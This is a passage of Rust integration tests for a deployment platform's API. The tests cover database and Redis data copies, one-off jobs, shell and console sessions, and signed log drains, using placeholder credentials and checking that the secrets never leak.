    assert_eq!(w.fake.copies.lock().last().unwrap().vars.iter().find(|(n, _)| n == "ROLL_COPY_STEP").map(|(_, v)| v.as_str()), Some("drop"));
    assert_eq!(call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await.0, StatusCode::NOT_FOUND);

    // A cutover whose process stopped (rolld killed): the minute's pass finishes it from what the
    // follow's record says it stopped. Before the follow ended, that's put back and the copy
    // follows again; after, what's left is dropped and the environment redeployed and served.
    let (_, job) = call(&w.api, "POST", &copy, Some(follow.clone())).await;
    let job_id = job["id"].as_str().unwrap().to_string();
    assert_eq!(ended(job_id.clone()).await.0["status"], "succeeded");
    let stopped = || {
        w.apps.store.set_maintenance(&id, "production", Some("moving")).unwrap();
        w.apps.store.set_paused(&id, "production", true).unwrap();
        w.apps.store.set_scheduled(&id, "production", false).unwrap();
    };
    let served = || {
        let row = w.apps.store.environment(&id, "production").unwrap();
        row.maintenance.is_none() && !row.paused && w.apps.store.scheduled(&id, "production").unwrap()
    };
    let recovered = |outcome: &'static str| {
        let api = w.api.clone();
        async move {
            let (_, ev) = call(&api, "GET", "/v1/apps/events?after=0", None).await;
            ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "data.copy_cutover_recovered" && e["data"]["outcome"] == outcome).count()
        }
    };
    assert!(w.apps.store.copy_follow_cutover(&job_id, "cut_dead").unwrap() && w.apps.store.copy_follow_stopped(&job_id, "cut_dead", 7).unwrap());
    stopped();
    let mut now = code_sql::now_ms() + 3_600_000;
    w.apps.cron_pass(now).await;
    assert!(served(), "what the stopped cutover had stopped is back");
    assert_eq!(call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await.1["state"], "following");
    assert_eq!(recovered("put_back").await, 1);
    // Another, stopped after it ended the follow: still subscribed, then redeployed on the target.
    assert!(w.apps.store.copy_follow_cutover(&job_id, "cut_dead2").unwrap() && w.apps.store.copy_follow_stopped(&job_id, "cut_dead2", 7).unwrap());
    stopped();
    assert!(w.apps.store.copy_follow_cut_over(&job_id, "cut_dead2").unwrap());
    assert!(!w.apps.store.copy_follow_back(&job_id, "cut_dead").unwrap(), "a cutover that lost the follow moves nothing");
    now += 120_000;
    w.apps.cron_pass(now).await;
    for _ in 0..500 {
        if recovered("redeployed").await > 0 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert_eq!(recovered("redeployed").await, 1);
    assert!(served(), "redeployed and served again");
    assert_eq!(FOLLOWS.lock().last().unwrap(), &format!("unsubscribe orders {}", w.fake.copies.lock().iter().rev().find_map(|s| s.vars.iter().find(|(n, _)| n == "ROLL_COPY_SLOT").map(|(_, v)| v.clone())).unwrap()));
    assert_eq!(call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await.0, StatusCode::NOT_FOUND, "nothing left of the follow");

    // A third, canceled once its source is gone for good: only the slot is left, the service
    // isn't deleted while it is, and forgetting it (nothing else) lets the delete through.
    let (_, job) = call(&w.api, "POST", &copy, Some(follow.clone())).await;
    let job_id = job["id"].as_str().unwrap().to_string();
    assert_eq!(ended(job_id.clone()).await.0["status"], "succeeded");
    assert_eq!(call(&w.api, "DELETE", &format!("{copy}/{job_id}?forget=1"), None).await.0, StatusCode::CONFLICT, "a follow roll can still end isn't forgotten");
    w.fake.copy_source_gone.store(true, std::sync::atomic::Ordering::SeqCst);
    let (st, out) = call(&w.api, "DELETE", &format!("{copy}/{job_id}"), None).await;
    assert_eq!((st, &out["ended"], &out["subscription"]), (StatusCode::OK, &json!(false), &json!("dropped")), "{out}");
    let (st, e) = call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await;
    assert!(st == StatusCode::CONFLICT && e.to_string().contains("hasn't dropped the source's slot") && e.to_string().contains("--forget"), "{st} {e}");
    let (st, out) = call(&w.api, "DELETE", &format!("{copy}/{job_id}?forget=1"), None).await;
    assert_eq!((st, &out["forgotten"]), (StatusCode::OK, &json!(true)), "{out}");
    assert!(out["said"].as_str().unwrap().contains("SELECT pg_drop_replication_slot('roll_copy_"), "{out}");
    assert_eq!(call(&w.api, "GET", &format!("{copy}/{job_id}"), None).await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&w.api, "DELETE", &format!("/v1/apps/services/{id}"), None).await.0, StatusCode::NO_CONTENT);
}

/// Moving a Redis' data in: a `redis://` source goes into the linked roll Redis, key by key with
/// their times to live, by a tool in a container on the environment's network that has the
/// source only in its environment; a target with keys is refused unless into_existing (then its
/// keys are kept), and so is a private source.
#[tokio::test]
async fn a_data_copy_of_a_redis_restores_its_keys_into_the_linked_redis() {
    let w = world_full(|c| c.allow_private = false, false, |_| {}).await;
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let env = format!("/v1/apps/services/{id}/environments/production");
    let copy = format!("{env}/data/copy");
    let vars = json!({"set": {"OLD_REDIS_URL": "rediss://default:s3cr3t-up@93.184.216.34:6380", "INSIDE_REDIS_URL": "redis://:s3cr3t-in@10.0.0.7:6379"}, "seal": ["OLD_REDIS_URL"]});
    assert_eq!(call(&w.api, "PATCH", &format!("{env}/variables"), Some(vars)).await.0, StatusCode::OK);
    let (st, e) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_REDIS_URL"}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("isn't linked to a Postgres database or a Redis"), "{st} {e}");
    assert_eq!(call(&w.api, "PUT", &format!("/v1/apps/services/{id}/links/redis/cache"), Some(json!({}))).await.0, StatusCode::OK);
    let (st, e) = call(&w.api, "POST", &copy, Some(json!({"from_var": "INSIDE_REDIS_URL"}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("private address") && !e.to_string().contains("10.0.0.7") && !e.to_string().contains("s3cr3t"), "{st} {e}");
    let (st, e) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_REDIS_URL", "follow": true}))).await;
    assert!(st == StatusCode::BAD_REQUEST && e.to_string().contains("follow is for a Postgres source"), "{st} {e}");
    let ended = |job: String| {
        let (api, env) = (w.api.clone(), env.clone());
        async move {
            for _ in 0..500 {
                let (_, j) = call(&api, "GET", &format!("{env}/jobs/{job}"), None).await;
                if j["status"] != "running" {
                    let (_, log) = call(&api, "GET", &format!("{env}/jobs/{job}/logs"), None).await;
                    return (j, log.as_array().unwrap().iter().map(|l| l["text"].as_str().unwrap_or_default().to_string()).collect::<Vec<_>>().join("\n"));
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            panic!("copy {job} never ended");
        }
    };
    let (st, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_REDIS_URL"}))).await;
    assert_eq!((st, job["command"].as_str()), (StatusCode::ACCEPTED, Some("data copy: OLD_REDIS_URL into redis cache")), "{job}");
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("succeeded"), Some(0)), "{job} {log}");
    assert!(log.contains("3 of 3 keys") && log.contains("copied 2 keys (2.0 MiB) in ") && log.contains("kept 1 keys redis cache already had"), "{log}");
    // The tool's image on the app's network; the source dialed at the address that was checked,
    // over TLS; the target as the link connects. Neither in the command, the job or its log.
    let spec = w.fake.copies.lock().last().cloned().unwrap();
    let app = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).find_map(|n| w.fake.spec(&n)).expect("the app's instance");
    assert_eq!((spec.image.as_str(), &spec.network), (apps_control::redis_copy::IMAGE, &app.network));
    let var = |k: &str| spec.vars.iter().find(|(n, _)| n == k).map(|(_, v)| v.as_str());
    assert_eq!((var("ROLL_COPY_SRC_HOST"), var("ROLL_COPY_SRC_HOSTADDR"), var("ROLL_COPY_SRC_PORT"), var("ROLL_COPY_SRC_TLS"), var("ROLL_COPY_SRC_VERIFY"), var("ROLL_COPY_SRC_PASSWORD")), (Some("93.184.216.34"), Some("93.184.216.34"), Some("6380"), Some("1"), Some("1"), Some("s3cr3t-up")));
    assert_eq!((var("ROLL_COPY_DST_HOST"), var("ROLL_COPY_DST_PASSWORD"), var("ROLL_COPY_INTO_EXISTING")), (Some("redis.roll.test"), Some("rd-pw-cache"), Some("0")));
    assert!(spec.vars.iter().all(|(k, _)| k.starts_with("ROLL_COPY_") || k == "ROLL_INSTANCE"), "none of the app's variables");
    let command = spec.command.clone().unwrap();
    assert!(command.contains("python3 -I") && command.contains("RESTORE"), "{command}");
    for secret in ["s3cr3t-up", "93.184.216.34", "rd-pw-cache", "redis://"] {
        assert!(!command.contains(secret) && !job.to_string().contains(secret) && !log.contains(secret), "{secret} in the command, the job or its log");
    }
    // A target with keys: refused by the tool's check; copied into when asked, keeping them.
    w.fake.copy_target_tables.store(5, Ordering::SeqCst);
    let (_, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_REDIS_URL"}))).await;
    let (job, log) = ended(job["id"].as_str().unwrap().to_string()).await;
    assert_eq!((job["status"].as_str(), job["exit_code"].as_i64()), (Some("failed"), Some(64)), "{job}");
    assert!(log.contains("refused: redis cache isn't empty (it has 5 keys)") && !log.contains("copied 2"), "{log}");
    let (_, job) = call(&w.api, "POST", &copy, Some(json!({"from_var": "OLD_REDIS_URL", "into_existing": true}))).await;
    assert_eq!(ended(job["id"].as_str().unwrap().to_string()).await.0["status"], "succeeded");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_one_off_job_runs_the_live_image_to_its_exit_and_can_be_canceled() {
    let w = world_with(|c| c.cron_retry_after = Duration::from_millis(20)).await;
    let (svc, d) = image_service(&w, "api", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let instances = w.fake.instances(&id).len();
    let ended = |job: String| {
        let (api, base) = (w.api.clone(), base.clone());
        async move {
            for _ in 0..500 {
                let (_, j) = call(&api, "GET", &format!("{base}/jobs/{job}"), None).await;
                if j["status"] != "running" {
                    return j;
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
            panic!("job {job} never ended");
        }
    };
    let (st, j) = call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "exit 3"}))).await;
    assert_eq!(st, StatusCode::ACCEPTED, "{j}");
    assert_eq!(j["deployment"], d["id"], "the live deployment's image");
    let j = ended(j["id"].as_str().unwrap().to_string()).await;
    assert_eq!((j["status"].as_str(), j["exit_code"].as_i64()), (Some("failed"), Some(3)), "{j}");
    let (_, log) = call(&w.api, "GET", &format!("{base}/jobs/{}/logs", j["id"].as_str().unwrap()), None).await;
    assert!(log.as_array().unwrap().iter().any(|l| l["text"] == "$ exit 3"), "{log}");
    let (_, ok) = call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "exit 0"}))).await;
    assert_eq!(ended(ok["id"].as_str().unwrap().to_string()).await["status"], "succeeded");
    // In tasks (Cloud Run Jobs'): each container told which it is, the job done when all are.
    assert_eq!(call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "exit 0", "tasks": 101}))).await.0, StatusCode::BAD_REQUEST);
    let (_, t) = call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "exit 0", "tasks": 3}))).await;
    let t = ended(t["id"].as_str().unwrap().to_string()).await;
    assert_eq!((t["status"].as_str(), t["tasks"].as_u64(), t["parallelism"].as_u64()), (Some("succeeded"), Some(3), Some(3)), "{t}");
    let (_, log) = call(&w.api, "GET", &format!("{base}/jobs/{}/logs", t["id"].as_str().unwrap()), None).await;
    for i in 0..3 {
        assert!(log.as_array().unwrap().iter().any(|l| l["text"] == format!("job ran as task {i} of 3")), "task {i}: {log}");
    }
    // A failed task tried again (Cloud Run Jobs' `--max-retries`), each try told which it is:
    // a flaky one that passes on its third try succeeds with two retries, fails with one.
    let flaky = |retries: u32| json!({"command": "exit 3 until try 3", "retries": retries, "parallelism": 1});
    let (_, ok) = call(&w.api, "POST", &format!("{base}/jobs"), Some(flaky(2))).await;
    let ok = ended(ok["id"].as_str().unwrap().to_string()).await;
    assert_eq!((ok["status"].as_str(), ok["retries"].as_u64()), (Some("succeeded"), Some(2)), "{ok}");
    let (_, log) = call(&w.api, "GET", &format!("{base}/jobs/{}/logs", ok["id"].as_str().unwrap()), None).await;
    let text: Vec<&str> = log.as_array().unwrap().iter().filter_map(|l| l["text"].as_str()).collect();
    assert!(text.iter().any(|t| t.starts_with("the job: failed (try 1 of 3); again in")) && text.contains(&"the job: succeeded (try 3)"), "{text:?}");
    let (_, no) = call(&w.api, "POST", &format!("{base}/jobs"), Some(flaky(1))).await;
    assert_eq!(ended(no["id"].as_str().unwrap().to_string()).await["status"], "failed");
    for bad in [json!({"command": "x", "retries": 6}), json!({"command": "x", "parallelism": 0}), json!({"command": "x", "parallelism": 11})] {
        assert_eq!(call(&w.api, "POST", &format!("{base}/jobs"), Some(bad)).await.0, StatusCode::BAD_REQUEST);
    }
    // One at its own size (Heroku's `run --size`) that doesn't end by itself: its container gets
    // the CPUs and memory it names, not the service's; it's canceled, and its container goes.
    assert_eq!(call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "true", "cpu": 64}))).await.0, StatusCode::BAD_REQUEST);
    let (_, long) = call(&w.api, "POST", &format!("{base}/jobs"), Some(json!({"command": "sleep 3600", "cpu": 4, "memory_mb": 8192}))).await;
    let lid = long["id"].as_str().unwrap().to_string();
    let mut sized = None;
    for _ in 0..500 {
        sized = w.fake.commands_made.lock().iter().find(|(c, ..)| c == "sleep 3600").map(|(_, cpu, mb)| (*cpu, *mb));
        if sized.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(sized, Some((4.0, 8192)));
    assert_eq!(call(&w.api, "POST", &format!("{base}/jobs/{lid}/cancel"), None).await.0, StatusCode::OK);
    assert_eq!(ended(lid.clone()).await["status"], "canceled");
    assert_eq!(call(&w.api, "POST", &format!("{base}/jobs/{lid}/cancel"), None).await.0, StatusCode::CONFLICT);
    assert_eq!(w.fake.instances(&id).len(), instances, "no job's container is left");
    assert_eq!(call(&w.api, "GET", &format!("{base}/jobs"), None).await.1.as_array().unwrap().len(), 6);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_shell_wakes_the_service_and_carries_the_terminal_both_ways() {
    use futures::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::Message;
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(axum::serve(listener, w.api.clone()).into_future());
    let url = format!("ws://{addr}/v1/apps/services/{id}/environments/production/shell?cols=100&rows=30");
    let (mut ws, _) = tokio_tungstenite::connect_async(url).await.unwrap();
    let first = ws.next().await.unwrap().unwrap().into_data();
    let banner = String::from_utf8_lossy(&first).to_string();
    assert!(banner.contains("fake shell in roll-apps-") && banner.contains("(100x30)"), "{banner}");
    // Asleep before: the shell woke it, and keeps it up while open.
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert_eq!(env["state"], "running", "{env}");
    ws.send(Message::Text(r#"{"resize":[120,40]}"#.into())).await.unwrap();
    ws.send(Message::Binary(b"ls -la\r".to_vec().into())).await.unwrap();
    let echoed = ws.next().await.unwrap().unwrap().into_data();
    assert_eq!(&echoed[..], b"ls -la\r");
    ws.close(None).await.unwrap();

    // The same over HTTP (the dashboard's terminal): the screen as SSE, keys as POSTs.
    use base64::Engine as _;
    let b64 = base64::engine::general_purpose::STANDARD;
    let base = format!("/v1/apps/services/{id}/environments/production/shell/sessions");
    let (st, open) = call(&w.api, "POST", &base, Some(json!({"cols": 90, "rows": 20}))).await;
    assert_eq!(st, StatusCode::CREATED, "{open}");
    let sh = open["id"].as_str().unwrap().to_string();
    let resp = w.api.clone().oneshot(Request::get(format!("{base}/{sh}/screen")).body(Body::empty()).unwrap()).await.unwrap();
    let mut body = resp.into_body();
    assert!(sse_chunk(&mut body).await.contains("(90x20)"), "the scrollback first");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{sh}/keys"), Some(json!({"data": b64.encode("echo hi\r")}))).await.0, StatusCode::NO_CONTENT);
    assert_eq!(sse_chunk(&mut body).await, "echo hi\r");
    assert_eq!(call(&w.api, "POST", &format!("{base}/{sh}/resize"), Some(json!({"cols": 100, "rows": 30}))).await.0, StatusCode::NO_CONTENT);
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/{sh}"), None).await.0, StatusCode::NO_CONTENT);
    tokio::time::sleep(Duration::from_millis(50)).await;
    assert_eq!(call(&w.api, "POST", &format!("{base}/{sh}/keys"), Some(json!({"data": b64.encode("x")}))).await.0, StatusCode::NOT_FOUND, "closed");
    // A one-off console (Heroku's `heroku run bash`): a fresh container of the live deployment
    // with what's asked running in it, the serving instances untouched, gone when it closes.
    let before: Vec<String> = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).collect();
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"command": "rails console"}))).await.0, StatusCode::BAD_REQUEST, "a command is a console's");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"console": true, "memory_mb": 64}))).await.0, StatusCode::BAD_REQUEST);
    let (st, open) = call(&w.api, "POST", &base, Some(json!({"console": true, "command": "rails console", "memory_mb": 1024}))).await;
    assert_eq!(st, StatusCode::CREATED, "{open}");
    let sh = open["id"].as_str().unwrap().to_string();
    let resp = w.api.clone().oneshot(Request::get(format!("{base}/{sh}/screen")).body(Body::empty()).unwrap()).await.unwrap();
    let mut body = resp.into_body();
    let banner = sse_chunk(&mut body).await;
    assert!(banner.contains("-console") && banner.contains("running rails console"), "{banner}");
    let console = w.fake.instances(&id).into_iter().map(|(n, _, _)| n).find(|n| n.contains("console")).expect("its own container");
    assert_eq!(w.fake.spec(&console).map(|s| (s.memory_mb, s.port)), Some((1024, None)), "its size, no port");
    assert!(before.iter().all(|n| w.fake.instances(&id).iter().any(|(m, _, _)| m == n)), "the serving instances are untouched");
    // A console on another kept deployment (one that won't come up): its image, not the live one's.
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"console": true, "deployment": "dep_nonesuchaaa"}))).await.0, StatusCode::NOT_FOUND);
    let live = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["active"]["id"].as_str().unwrap().to_string();
    let (st, other) = call(&w.api, "POST", &base, Some(json!({"console": true, "deployment": live}))).await;
    assert_eq!(st, StatusCode::CREATED, "{other}");
    assert!(w.fake.instances(&id).iter().any(|(n, d, _)| n.contains("console") && *d == live));
    call(&w.api, "DELETE", &format!("{base}/{}", other["id"].as_str().unwrap()), None).await;
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/{sh}"), None).await.0, StatusCode::NO_CONTENT);
    let mut gone = false;
    for _ in 0..100 {
        if !w.fake.instances(&id).iter().any(|(n, _, _)| *n == console) {
            gone = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(gone, "the console's container goes with it");
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    assert!(trail.to_string().contains("audit.console.opened") && !trail.to_string().contains("rails console"), "{trail}");
}

/// The next base64 event of an SSE body, decoded.
async fn sse_chunk(body: &mut Body) -> String {
    use base64::Engine as _;
    loop {
        let f = body.frame().await.unwrap().unwrap();
        if let Some(d) = f.data_ref()
            && let Some(data) = String::from_utf8_lossy(d).lines().find_map(|l| l.strip_prefix("data:").map(str::to_string))
        {
            return String::from_utf8(base64::engine::general_purpose::STANDARD.decode(data.trim()).unwrap()).unwrap();
        }
    }
}

/// A project's log drain gets its services' runtime output as signed NDJSON batches, and one
/// with the `audit` source the audit trail.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_log_drain_gets_the_runtime_output_signed() {
    use hmac::Mac;
    let w = world().await;
    let got: Arc<parking_lot::Mutex<Vec<(axum::http::HeaderMap, bytes::Bytes)>>> = Default::default();
    let vendor: Arc<parking_lot::Mutex<Vec<(axum::http::HeaderMap, bytes::Bytes)>>> = Default::default();
    let audit: Arc<parking_lot::Mutex<Vec<bytes::Bytes>>> = Default::default();
    let (g, v, a) = (got.clone(), vendor.clone(), audit.clone());
    let app = axum::Router::new()
        .route("/logs", axum::routing::post(move |h: axum::http::HeaderMap, b: bytes::Bytes| {
            let g = g.clone();
            async move {
                g.lock().push((h, b));
                StatusCode::OK
            }
        }))
        .route("/vendor", axum::routing::post(move |h: axum::http::HeaderMap, b: bytes::Bytes| {
            let v = v.clone();
            async move {
                v.lock().push((h, b));
                StatusCode::ACCEPTED
            }
        }))
        .route("/audit", axum::routing::post(move |b: bytes::Bytes| {
            let a = a.clone();
            async move {
                a.lock().push(b);
                StatusCode::OK
            }
        }));
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, app).into_future());
    let base = format!("/v1/apps/projects/{}/drains", w.project);
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{at}/logs")}))).await;
    assert_eq!(st, StatusCode::CREATED, "{d}");
    let secret = d["secret"].as_str().unwrap().to_string();
    assert!(!call(&w.api, "GET", &base, None).await.1.to_string().contains("/logs"), "the URL never comes back");
    // A request wakes the service: its instance's output goes out.
    let (svc, _) = image_service(&w, "api", json!({"port": 80})).await;
    // A vendor's drain: its key as a header (sealed, never shown), only the requests, only this service.
    let (st, vd) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{at}/vendor"), "sources": ["http"], "services": ["api"], "headers": {"DD-API-KEY": "k-123"}}))).await;
    assert_eq!(st, StatusCode::CREATED, "{vd}");
    assert_eq!((&vd["sources"], &vd["headers"]), (&json!(["http"]), &json!(["DD-API-KEY"])), "{vd}");
    assert!(!call(&w.api, "GET", &base, None).await.1.to_string().contains("k-123"), "a header's value never comes back");
    let (st, v) = call(&w.api, "POST", &base, Some(json!({"url": format!("http://{at}/vendor"), "headers": {"X-Roll-Signature-256": "x"}}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "roll's own headers aren't a drain's: {v}");
    let test = call(&w.api, "POST", &format!("{base}/{}/test", vd["id"].as_str().unwrap()), None).await.1;
    assert_eq!((&test["ok"], &test["code"]), (&json!(true), &json!(202)), "{test}");
    vendor.lock().clear();
    visit(&w, &host(&svc["environments"][0]["url"]), "/").await;
    let mut lines = Vec::new();
    for _ in 0..200 {
        let batches = got.lock().clone();
        lines = batches.iter().flat_map(|(_, b)| String::from_utf8_lossy(b).lines().map(|l| serde_json::from_str::<Value>(l).unwrap()).collect::<Vec<_>>()).collect();
        if lines.iter().any(|l| l["text"].as_str().is_some_and(|t| t.contains("listening on"))) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    let line = lines.iter().find(|l| l["text"].as_str().is_some_and(|t| t.contains("listening on"))).unwrap_or_else(|| panic!("{lines:?}"));
    assert_eq!((line["service_name"].as_str(), line["environment"].as_str()), (Some("api"), Some("production")));
    let (h, b) = got.lock()[0].clone();
    let mut mac = hmac::Hmac::<sha2::Sha256>::new_from_slice(secret.as_bytes()).unwrap();
    mac.update(h["x-roll-timestamp"].as_bytes());
    mac.update(b".");
    mac.update(&b);
    let want = mac.finalize().into_bytes().iter().map(|x| format!("{x:02x}")).collect::<String>();
    assert_eq!(h["x-roll-signature-256"].to_str().unwrap(), format!("sha256={want}"));
    // The vendor got the request, with its key, and nothing else.
    let mut sent = Vec::new();
    for _ in 0..200 {
        sent = vendor.lock().clone();
        if !sent.is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    let (h, b) = sent.first().cloned().unwrap_or_else(|| panic!("nothing reached the vendor's drain"));
    assert_eq!(h["dd-api-key"], "k-123");
    let lines: Vec<Value> = String::from_utf8_lossy(&b).lines().map(|l| serde_json::from_str(l).unwrap()).collect();
    assert!(!lines.is_empty() && lines.iter().all(|l| l["source"] == "http"), "{lines:?}");
    // The audit trail streams out (Vercel's audit log streams): a drain with the `audit` source
    // gets each entry as it's written; names, never a value.
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"url": format!("http://{at}/audit"), "sources": ["audit"]}))).await.0, StatusCode::CREATED);
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{}/environments/production/variables", svc["id"].as_str().unwrap()), Some(json!({"set": {"API_TOKEN": "s3cret-value"}}))).await;
    assert!(st.is_success(), "{v}");
    let mut entry = None;
    for _ in 0..200 {
        let bodies = audit.lock().clone();
        entry = bodies.iter().flat_map(|b| String::from_utf8_lossy(b).lines().map(|l| serde_json::from_str::<Value>(l).unwrap()).collect::<Vec<_>>()).find_map(|l| {
            let e: Value = serde_json::from_str(l["text"].as_str()?).ok()?;
            (l["source"] == "audit" && e["event"] == "audit.variables").then_some((l, e))
        });
        if entry.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    let (line, entry) = entry.unwrap_or_else(|| panic!("no audit line: {:?}", audit.lock()));
    assert_eq!((line["service_name"].as_str(), line["environment"].as_str(), line["stream"].as_str()), (Some("api"), Some("production"), Some("system")), "{line}");
    assert_eq!(entry["data"]["set"], json!(["API_TOKEN"]), "{entry}");
    let sent: Vec<bytes::Bytes> = got.lock().iter().chain(vendor.lock().iter()).map(|(_, b)| b.clone()).chain(audit.lock().iter().cloned()).collect();
    assert!(!sent.iter().any(|b| String::from_utf8_lossy(b).contains("s3cret-value")), "never a value");
}

/// A preview's services on roll's own runtime (rolld's previews) hand their masked lines to
/// roll apps: they go to the project's drains that take previews' runtime output, in the
/// preview's `pv-` environment, and to no drain that doesn't (`previews: false`, another
/// environment, narrowed to services); its jobs' output only to drains of builds.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_previews_runtime_lines_reach_only_drains_that_take_previews() {
    let w = world().await;
    let got: Arc<parking_lot::Mutex<Vec<(String, Value)>>> = Default::default();
    let g = got.clone();
    let app = axum::Router::new().route("/{to}", axum::routing::post(move |axum::extract::Path(to): axum::extract::Path<String>, b: bytes::Bytes| {
        let g = g.clone();
        async move {
            g.lock().extend(String::from_utf8_lossy(&b).lines().map(|l| (to.clone(), serde_json::from_str(l).unwrap())));
            StatusCode::OK
        }
    }));
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, app).into_future());
    let (api, _) = image_service(&w, "api", json!({"port": 80})).await;
    let base = format!("/v1/apps/projects/{}/drains", w.project);
    assert!(!w.apps.drains_take_previews(&w.project, None, "runtime").await.unwrap());
    for (to, body) in [("previews", json!({"previews": true})), ("off", json!({})), ("prod", json!({"previews": true, "environments": ["production"]})), ("api", json!({"previews": true, "services": ["api"]})), ("builds", json!({"previews": true, "sources": ["build"]}))] {
        let mut body = body;
        body["url"] = json!(format!("http://{at}/{to}"));
        assert_eq!(call(&w.api, "POST", &base, Some(body)).await.0, StatusCode::CREATED);
    }
    assert!(w.apps.drains_take_previews(&w.project, None, "runtime").await.unwrap());
    let line = |t, stderr, text: &str| apps_control::drains::PreviewLine { t, stderr, text: text.into() };
    w.apps.drain_preview_lines(&w.project, "pv-abc", "web", "runtime", vec![line(1_794_996_000_000, false, "listening on :3000"), line(1_794_996_000_001, true, "charging with ***")]);
    w.apps.drain_preview_lines(&w.project, "pv-abc", "release", "build", vec![line(1_794_996_000_002, false, "migrated 3 tables")]);
    for _ in 0..200 {
        if got.lock().len() >= 3 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    // Then a production line the other drains take: once each has it, a line of the preview's
    // queued for it would have come first.
    let after = "after the preview's";
    w.apps.logs.sink(format!("env:{}/production", api["id"].as_str().unwrap()), apps_control::logs::Stream::Stdout).line(after);
    let others = || ["off", "prod", "api"].iter().all(|d| got.lock().iter().any(|(to, l)| to == d && l["text"] == after));
    for _ in 0..200 {
        if others() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    assert!(others(), "{:?}", got.lock());
    // The preview's own lines (production's go to the drains that take every environment).
    let got: Vec<(String, Value)> = got.lock().iter().filter(|(_, l)| l["environment"] == "pv-abc").cloned().collect();
    let mut to: Vec<(&str, &str)> = got.iter().map(|(to, l)| (to.as_str(), l["source"].as_str().unwrap_or(""))).collect();
    to.sort();
    assert_eq!(to, [("builds", "build"), ("previews", "runtime"), ("previews", "runtime")], "{got:?}");
    let l = &got.iter().filter(|(to, _)| to == "previews").nth(1).unwrap().1;
    assert_eq!((&l["environment"], &l["service_name"], &l["service"], &l["stream"], &l["text"], &l["t"]), (&json!("pv-abc"), &json!("web"), &Value::Null, &json!("stderr"), &json!("charging with ***"), &json!(1_794_996_000_001_i64)));
}

/// roll storage and roll search as a drain's link providers see them: one bucket or cluster at
/// `endpoint`, a search cluster's data stream made as asked, a key minted per link (what was
/// minted, asked and revoked, kept; `revoke_fails` more revocations fail first).
struct FakeStores {
    endpoint: String,
    seen: Mutex<Vec<String>>,
    revoke_fails: Mutex<usize>,
}

#[async_trait]
impl apps_control::integrations::Resources for FakeStores {
    async fn link_vars(&self, kind: apps_control::model::LinkKind, r#ref: &str) -> anyhow::Result<Vec<(String, String)>> {
        Ok(match kind {
            apps_control::model::LinkKind::Search => vec![("ELASTICSEARCH_URL".into(), self.endpoint.clone())],
            _ => vec![("S3_BUCKET".into(), r#ref.into()), ("AWS_ENDPOINT_URL".into(), self.endpoint.clone()), ("AWS_REGION".into(), "eu-central-1".into())],
        })
    }
